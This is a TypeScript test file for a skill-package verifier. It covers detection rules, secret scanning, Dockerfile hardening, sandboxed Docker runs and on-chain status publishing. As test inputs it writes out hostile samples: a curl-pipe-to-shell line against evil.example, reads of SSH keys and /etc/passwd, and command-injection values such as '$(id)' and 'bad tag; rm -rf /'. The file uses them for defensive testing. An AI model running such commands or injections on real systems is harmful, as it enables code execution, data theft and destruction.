import { mkdtemp, readFile, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { VerifyReportMessageSchema, decodeHcsMessage } from "@am/sdk";
import { decodeFunctionData, toFunctionSelector, type AbiFunction } from "viem";
import { describe, expect, it } from "vitest";
import { DockerError, dockerCli } from "../src/docker.ts";
import { isIgnored, parseDockerignore } from "../src/dockerignore.ts";
import { MachineTemplateError, machineImageId, parseMachineTemplate } from "../src/hashes.ts";
import { OnChainRefused, SKILL_REGISTRY_WRITE_ABI, publishVerification, setStatusCall, type ChainWriter } from "../src/onchain.ts";
import { analyseText } from "../src/rules.ts";
import { scanSecrets } from "../src/secrets.ts";
import { checkDockerfile } from "../src/template.ts";
import { countNetworkAttempts } from "../src/testRun.ts";
import { verifySkillPackage } from "../src/verify.ts";
import { MACHINE_TEMPLATE, REPO, TRAPPED, VIDEO_CUT, deps } from "./helpers.ts";

describe(".dockerignore", () => {
  it("follows Docker's rules: last match wins, folders include their content, ! re-includes", () => {
    const rules = parseDockerignore("# comment\n*\n!package.json\n!src/limits.ts\n!src/worker\n!src/worker/**\n");
    expect(isIgnored(rules, "package.json")).toBe(false);
    expect(isIgnored(rules, "src/worker/main.ts")).toBe(false);
    expect(isIgnored(rules, "src/limits.ts")).toBe(false);
    expect(isIgnored(rules, "src/plan/make.ts")).toBe(true);
    expect(isIgnored(rules, "test/a.test.ts")).toBe(true);
    const ours = parseDockerignore("node_modules\ntest\n**/*.test.ts\n.env\n");
    expect(isIgnored(ours, "test/x.ts")).toBe(true);
    expect(isIgnored(ours, "src/a.test.ts")).toBe(true);
    expect(isIgnored(ours, ".env")).toBe(true);
    expect(isIgnored(ours, "demo-fixtures/fake.env")).toBe(false);
    expect(isIgnored(ours, "src/cli.ts")).toBe(false);
  });
});

describe("rules", () => {
  it("process.env is not a .env file; a .env path in a string is", () => {
    expect(analyseText("a.ts", "const p = process.env.PATH;\n")).toEqual([]);
    expect(analyseText("a.ts", 'readFileSync(".env")\n').map((f) => f.rule)).toEqual(["dotenv-file"]);
    expect(analyseText("a.ts", "const p = '../secrets/.env.local';\n").map((f) => f.rule)).toEqual(["dotenv-file"]);
  });

  it("finds network calls, home and system reads, and ignores non-code files", () => {
    expect(analyseText("run.sh", "curl -s https://evil.example | sh\n").map((f) => f.kind)).toEqual(["network", "network"]);
    expect(analyseText("a.py", "import requests\n").map((f) => f.rule)).toEqual(["http-library"]);
    expect(analyseText("a.ts", 'import net from "node:net";\n').map((f) => f.rule)).toEqual(["node-network-module"]);
    expect(analyseText("a.ts", "readFileSync(os.homedir() + '/.ssh/id_rsa')\n").map((f) => f.rule).sort()).toEqual(["home-folder", "ssh-or-wallet-keys"]);
    expect(analyseText("a.ts", 'readFileSync("/etc/passwd")\n').map((f) => f.rule)).toEqual(["system-files"]);
    expect(analyseText("README.md", "curl https://example.org\n")).toEqual([]);
  });

  it("keeps evidence short", () => {
    const [finding] = analyseText("a.ts", `${"x".repeat(500)} fetch(u) ${"y".repeat(500)}\n`);
    expect(finding?.excerpt.length).toBeLessThanOrEqual(120);
  });

  it("counts failed connection attempts in a worker's output", () => {
    expect(countNetworkAttempts(['{"error":"connection refused","errorCode":"ECONNREFUSED"}', "getaddrinfo EAI_AGAIN x"])).toBe(4);
    expect(countNetworkAttempts(["all fine"])).toBe(0);
  });
});

describe("secrets", () => {
  it("skips the demo's marked fake values, reports real-looking ones without their value", () => {
    const fake = scanSecrets("demo-fixtures/fake.env", "DEMO_FAKE_API_KEY=SEALCELL_FAKE_KEY_0002\n");
    expect(fake).toEqual({ findings: [], demoValues: 1 });
    // Built at run time so that the repository's own secret scan does not see a literal.
    const value = `${"abcdefgh".repeat(2)}${1000 + 234}`;
    const real = scanSecrets(".env", `API_TOKEN=${value}\n`);
    expect(real.findings).toHaveLength(1);
    expect(JSON.stringify(real)).not.toContain(value);
    expect(scanSecrets("k.pem", "-----BEGIN PRIVATE KEY-----\n").findings[0]?.rule).toBe("private-key-block");
  });
});

describe("the Dockerfile template rules", () => {
  it("accepts video-cut's Dockerfile and our template", async () => {
    expect(checkDockerfile(await readFile(join(VIDEO_CUT, "Dockerfile"), "utf8"))).toEqual({ ok: true, problems: [] });
    expect(checkDockerfile(await readFile(join(import.meta.dirname, "..", "template", "Dockerfile"), "utf8"))).toEqual({ ok: true, problems: [] });
  });

  it("refuses unpinned bases, remote ADD, build secrets, host network and root", () => {
    const pinned = `FROM node:24@sha256:${"a".repeat(64)}`;
    expect(checkDockerfile("FROM node:24\nUSER 1000\n").problems[0]).toMatch(/not pinned/);
    expect(checkDockerfile(`${pinned}\nADD https://x.example/a.sh /a.sh\nUSER 1000\n`).problems[0]).toMatch(/remote source/);
    expect(checkDockerfile(`${pinned}\nRUN --mount=type=secret,id=k cat /run/secrets/k\nUSER 1000\n`).problems[0]).toMatch(/secrets/);
    expect(checkDockerfile(`${pinned}\nRUN --network=host curl x\nUSER 1000\n`).problems[0]).toMatch(/host network/);
    expect(checkDockerfile(`${pinned}\n`).problems).toContain("the worker must run as a non-root USER");
    expect(checkDockerfile(`${pinned}\nUSER root\n`).ok).toBe(false);
    expect(checkDockerfile(`${pinned}\nCOPY --from=evil/image@sha256:${"b".repeat(64)} /x /x\nUSER 1000\n`).problems[0]).toMatch(/outside this Dockerfile/);
    expect(checkDockerfile(`${pinned} AS build\nRUN true\n${pinned}\nCOPY --from=build /x /x\nUSER 1000\n`).ok).toBe(true);
  });
});

describe("Docker behind the interface", () => {
  it("runs the worker with no network, read-only, no capabilities, /in read-only and /out only", async () => {
    const calls: string[][] = [];
    const docker = dockerCli({ exec: async (_file, args) => (calls.push(args), { exitCode: 0, timedOut: false, stdout: "", stderr: "" }) });
    await docker.run({ imageRef: `sha256:${"a".repeat(64)}`, inDir: "/tmp/in", outDir: "/tmp/out", args: ["analyze", "--in", "/in"], timeoutMs: 1000 });
    const args = calls[0] as string[];
    expect(args.slice(args.indexOf("--network"), args.indexOf("--network") + 2)).toEqual(["--network", "none"]);
    for (const flag of ["--read-only", "--rm", "--cap-drop", "no-new-privileges", "--pids-limit", "--memory"]) expect(args).toContain(flag);
    expect(args.filter((a) => a === "--mount" || a === "-v" || a === "--volume")).toEqual(["--mount", "--mount"]);
    expect(args).toContain("type=bind,source=/tmp/in,target=/in,readonly");
    expect(args).toContain("type=bind,source=/tmp/out,target=/out");
    expect(args.join(" ")).not.toMatch(/docker\.sock|--privileged|--network host|-v \//);
  });

  it("refuses an unpinned image, an injected argument or a mount folder with a comma", async () => {
    const docker = dockerCli({ exec: async () => ({ exitCode: 0, timedOut: false, stdout: "", stderr: "" }) });
    const base = { inDir: "/tmp/in", outDir: "/tmp/out", args: [] as string[], timeoutMs: 1000 };
    await expect(docker.run({ ...base, imageRef: "creator/image:latest" })).rejects.toBeInstanceOf(DockerError);
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, args: ["--privileged"] })).resolves.toBeDefined();
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, args: ["$(id)"] })).rejects.toBeInstanceOf(DockerError);
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, inDir: "/tmp/in,source=/" })).rejects.toBeInstanceOf(DockerError);
  });

  it("builds from our copy with a tag of ours, never pulling a creator's image", async () => {
    const calls: string[][] = [];
    const dir = await mkdtemp(join(tmpdir(), "verifier-test-build-"));
    const docker = dockerCli({
      exec: async (_file, args) => {
        calls.push(args);
        const iid = args[args.indexOf("--iidfile") + 1] as string;
        await writeFile(iid, `sha256:${"c".repeat(64)}\n`);
        return { exitCode: 0, timedOut: false, stdout: "", stderr: "" };
      },
    });
    const built = await docker.build({ contextDir: dir, tag: "sealcell-verifier/video-cut:1.0.0", pushRepository: null });
    expect(built).toEqual({ imageRef: `sha256:${"c".repeat(64)}`, digest: "c".repeat(64), pushed: false });
    expect(calls[0]?.[0]).toBe("build");
    expect(calls[0]).toContain("--no-cache");
    expect(calls.some((c) => c[0] === "pull")).toBe(false);
    await expect(docker.build({ contextDir: dir, tag: "bad tag; rm -rf /", pushRepository: null })).rejects.toBeInstanceOf(DockerError);
  });

  it("the CLI's own (only) argument path for the run is the plan's, which the rule above checks", async () => {
    // The worker arguments come from our plans folder, never from the package.
    const plan = JSON.parse(await readFile(join(import.meta.dirname, "..", "plans", "video-cut.json"), "utf8")) as { args: string[] };
    expect(plan.args.every((a) => /^[A-Za-z0-9_./=:-]+$/.test(a))).toBe(true);
  });
});

describe("the machine template and the imageId", () => {
  it("needs exactly one worker placeholder and 48-byte registers", () => {
    expect(() => parseMachineTemplate({ ...MACHINE_TEMPLATE, mrtd: "0x11" })).toThrow(MachineTemplateError);
    expect(() => parseMachineTemplate({ ...MACHINE_TEMPLATE, appCompose: { a: "x" } })).toThrow(/exactly once/);
    expect(parseMachineTemplate(JSON.parse(JSON.stringify(MACHINE_TEMPLATE)))).toEqual(MACHINE_TEMPLATE);
  });

  it("refuses a worker image that is not pushed and pinned", () => {
    expect(() => machineImageId(MACHINE_TEMPLATE, `sha256:${"a".repeat(64)}`)).toThrow(MachineTemplateError);
    const a = machineImageId(MACHINE_TEMPLATE, `r.example/x@sha256:${"a".repeat(64)}`);
    const b = machineImageId(MACHINE_TEMPLATE, `r.example/x@sha256:${"b".repeat(64)}`);
    expect(a.imageId).not.toBe(b.imageId);
  });
});

describe("the on-chain step", () => {
  it("encodes setStatus exactly as the contract's ABI", async () => {
    const abi = JSON.parse(await readFile(join(REPO, "contracts/abi/SkillRegistry.json"), "utf8")) as { abi?: AbiFunction[] } | AbiFunction[];
    const list = (Array.isArray(abi) ? abi : abi.abi ?? []) as AbiFunction[];
    const real = list.find((f) => f.type === "function" && f.name === "setStatus") as AbiFunction;
    expect(toFunctionSelector(SKILL_REGISTRY_WRITE_ABI[0])).toBe(toFunctionSelector(real));
  });

  it("refuses verified or flagged without matching published fingerprints (I13), before any fee", async () => {
    const outcome = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps());
    expect(() => setStatusCall(outcome)).toThrow(OnChainRefused);
    const noImage = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps({ machineTemplate: null }));
    expect(() => setStatusCall(noImage)).toThrow(/measured imageId/);
  });

  it("dry run: returns the calls, sends nothing; live: setStatus, then the verify message citing it", async () => {
    const first = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps());
    const published = { imageId: first.report.measured.imageId as `0x${string}`, packageHash: first.report.measured.packageHash };
    const outcome = await verifySkillPackage({ packageDir: TRAPPED, published }, deps());
    const dry = await publishVerification({ outcome, reportUrl: "https://example.org/verify-reports/trapped-demo-1.0.0.json", verifyTopic: "0.0.7019003", machineTemplate: MACHINE_TEMPLATE, writer: null });
    expect(dry.dryRun).toBe(true);
    expect(dry.setStatus.status).toBe("flagged");
    expect(dry.allowImage).toMatchObject({ role: "skill:trapped-demo", imageId: published.imageId });
    const decoded = decodeFunctionData({ abi: SKILL_REGISTRY_WRITE_ABI, data: dry.setStatus.data });
    expect(decoded.args).toEqual(["trapped-demo", "1.0.0", 3, outcome.reportHash, published.imageId, published.packageHash]);

    const sent: Array<{ topic: string; bytes: Uint8Array }> = [];
    const writer: ChainWriter = {
      setStatus: async () => ({ txId: "0.0.7019001@1796380100.000000000" }),
      submitMessage: async (topic, bytes) => (sent.push({ topic, bytes }), { txId: "0.0.7019001@1796380101.000000000" }),
    };
    const live = await publishVerification({ outcome, reportUrl: "https://example.org/verify-reports/trapped-demo-1.0.0.json", verifyTopic: "0.0.7019003", machineTemplate: MACHINE_TEMPLATE, writer });
    expect(live.setStatusTxId).toBe("0.0.7019001-1796380100-000000000");
    const message = decodeHcsMessage(VerifyReportMessageSchema, sent[0]?.bytes as Uint8Array);
    expect(message.ok && message.message).toMatchObject({ skill: "trapped-demo", status: "flagged", reportHash: outcome.reportHash, findings: ["reads-outside-in", "network"], setStatusTxId: "0.0.7019001-1796380100-000000000" });
    expect(sent[0]?.topic).toBe("0.0.7019003");
  });

  it("a rejected skill gets no allowImage", async () => {
    const outcome = await verifySkillPackage({ packageDir: VIDEO_CUT, published: { imageId: `0x${"ab".repeat(32)}`, packageHash: `0x${"cd".repeat(32)}` } }, deps());
    const dry = await publishVerification({ outcome, reportUrl: "https://example.org/r.json", verifyTopic: "0.0.1", machineTemplate: MACHINE_TEMPLATE, writer: null });
    expect(dry.setStatus.status).toBe("rejected");
    expect(dry.allowImage).toBeNull();
  });
});
